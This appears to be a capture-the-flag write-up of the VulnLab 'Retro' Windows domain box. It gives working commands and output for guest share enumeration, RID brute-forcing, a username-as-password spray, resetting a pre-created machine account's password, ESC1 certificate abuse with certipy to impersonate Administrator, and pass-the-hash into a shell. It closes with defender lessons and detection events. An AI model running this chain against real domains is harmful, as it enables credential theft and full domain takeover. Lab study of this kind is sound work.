---
aliases: ["/writeups/vulnlab-retro/"]
title: "VulnLab — Retro"
date: 2026-11-28
side: "red"
summary: "A guest-readable share leaks that trainees share one weak account, a pre-created machine account (BANKING$) still has its lowercase-name password, and an ESC1-vulnerable ADCS template lets that machine account mint an Administrator certificate for a clean DA."
tags: ["vulnlab", "active-directory", "adcs", "esc1", "certipy", "pre-created-computer"]
---
**Box:** Retro &nbsp;·&nbsp; **Platform:** VulnLab &nbsp;·&nbsp; **OS:** Windows (AD / `retro.vl`) &nbsp;·&nbsp; **Difficulty:** Easy &nbsp;·&nbsp; **IP:** 10.129.231.189

{{< figure src="solved.png" alt="HTB solved badge for Retro" class="solved-badge" >}}

Retro is a tidy tour of three AD misconfigurations that stack: a shared "just use one account" password handed out in a readable share, a pre-created computer object left with its default password, and an Active Directory Certificate Services template vulnerable to ESC1. The last one turns a machine account into Domain Admin without a single exploit binary.

## Recon

```bash
sudo nmap -sV -sC 10.129.231.189
```

The scan is a textbook domain controller — DNS (53), Kerberos (88), LDAP (389/636/3268), SMB (445), RDP (3389) — with `DNS_Domain_Name: retro.vl` and `NetBIOS_Computer_Name: DC`. SMB signing is enabled and required.

```bash
echo "10.129.231.189  retro.vl dc.retro.vl" | sudo tee -a /etc/hosts
```

### SMB — guest access and shares

The guest account is enabled:

```bash
nxc smb retro.vl -u "Guest" -p ""
# [+] retro.vl\Guest:
```

Enumerating shares as guest surfaces two non-default ones, both readable:

```bash
nxc smb retro.vl -u "Guest" -p "" --shares
```

```text
Share           Permissions     Remark
-----           -----------     ------
IPC$            READ            Remote IPC
NETLOGON                        Logon server share
Notes
SYSVOL                          Logon server share
Trainees        READ
```

`Trainees` is readable and holds a single note:

```bash
smbclient //retro.vl/Trainees -U 'Guest'
smb: \> get Important.txt
```

```text
Dear Trainees,

I know that some of you seemed to struggle with remembering strong and unique passwords.
So we decided to bundle every one of you up into one account.
Stop bothering us. Please. We have other stuff to do than resetting your password every day.

Regards
The Admins
```

So one shared account exists for all trainees — a strong hint that a username-equals-password guess will land.

### Finding the accounts (RID brute)

```bash
nxc smb retro.vl -u "Guest" -p "" --rid-brute
```

Among the defaults, five non-default accounts stand out — notably **`BANKING$`** (a machine account, by the trailing `$`), **`trainee`**, **`jburley`** and **`tblack`**.

A username-as-password spray against those accounts hits on `trainee`:

```bash
nxc smb retro.vl -u users.txt -p users.txt --continue-on-success
# [+] retro.vl\trainee:trainee
```

That's enough to read the `Notes` share and grab the user flag:

```bash
smbclient //retro.vl/Notes -U 'trainee%trainee'
smb: \> get user.txt
smb: \> get ToDo.txt
```

## Foothold → BANKING$ (pre-created computer account)

`ToDo.txt` points at the old pre-created machine account from finance — the `BANKING$` account seen in the RID brute. When a computer account is pre-created with *"Assign this computer account as a pre-Windows 2000 computer,"* its password is set to the account name in lowercase. If the account has never authenticated, that password can still be changed by anyone who knows it.

Verifying and resetting it:

```bash
impacket-changepasswd retro.vl/'banking$':banking@10.129.231.189 \
  -newpass 'test123' -protocol rpc-samr
# [*] Password was changed successfully.

crackmapexec smb retro.vl -u 'banking$' -p 'test123'
# [+] retro.vl\banking$:test123
```

## Privilege escalation — ADCS ESC1

With a valid machine account, check for Active Directory Certificate Services:

```bash
certipy-ad find -u 'banking$' -p 'test123' -dc-ip 10.129.231.189 -vulnerable -stdout
```

```text
Template Name : RetroClients
  Enrollee Supplies Subject : True
  Client Authentication     : True
  Enrollment Rights         : RETRO.VL\Domain Computers ...
  [!] Vulnerabilities
    ESC1 : Enrollee supplies subject and template allows client authentication.
```

`RetroClients` is **ESC1-vulnerable**: it allows the enrollee to supply the subject *and* permits client authentication, and `Domain Computers` (which `BANKING$` is a member of) can enroll. That means `BANKING$` can request a certificate **as Administrator**:

```bash
certipy-ad req \
  -u 'banking$' -p 'test123' \
  -dc-ip 10.129.231.189 \
  -ca retro-DC-CA \
  -template RetroClients \
  -upn Administrator \
  -target dc.retro.vl \
  -key-size 4096 \
  -sid S-1-5-21-2983547755-698260136-4283918172-500
# [*] Saving certificate and private key to 'administrator.pfx'
```

> If you hit `KRB_AP_ERR_SKEW`, sync your clock to the DC first: `sudo ntpdate retro.vl`.

Authenticate with the certificate to pull the Administrator NT hash:

```bash
certipy-ad auth -pfx 'administrator.pfx' -username 'administrator' \
  -domain 'retro.vl' -dc-ip 10.129.231.189
# [*] Got hash for 'administrator@retro.vl': aad3b435b51404eeaad3b435b51404ee:252fac7066d93dd009d4fd2cd0368389
```

Pass-the-hash into a shell and read root:

```bash
evil-winrm -u Administrator -H 252fac7066d93dd009d4fd2cd0368389 -i retro.vl
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
# 40fce***************************
```

## What a defender should have caught

- **A shared account advertised in a readable share.** The `Trainees` note tells an attacker exactly what to try, and a username-equals-password account makes the guess free. Shared credentials should not exist; if they must, they don't belong in a guest-readable share.
- **A pre-created computer account left dormant.** `BANKING$` kept its lowercase-name default password because it never authenticated. Pre-created computer objects should be provisioned and joined promptly, or removed — a dormant one is a credential anyone can claim.
- **An ESC1 template open to `Domain Computers`.** *Enrollee supplies subject* + *client authentication* + broad enrollment rights is a textbook domain-takeover primitive. Remove `ENROLLEE_SUPPLIES_SUBJECT`, require manager approval, and scope enrollment rights tightly. Certipy run defensively (or a periodic ADCS audit) flags this in seconds.
- **No alerting on certificate requests for privileged UPNs.** A certificate issued with UPN `Administrator` to a machine account is a high-signal event (ADCS issuance logs, Event ID 4886/4887) that should fire a detection.
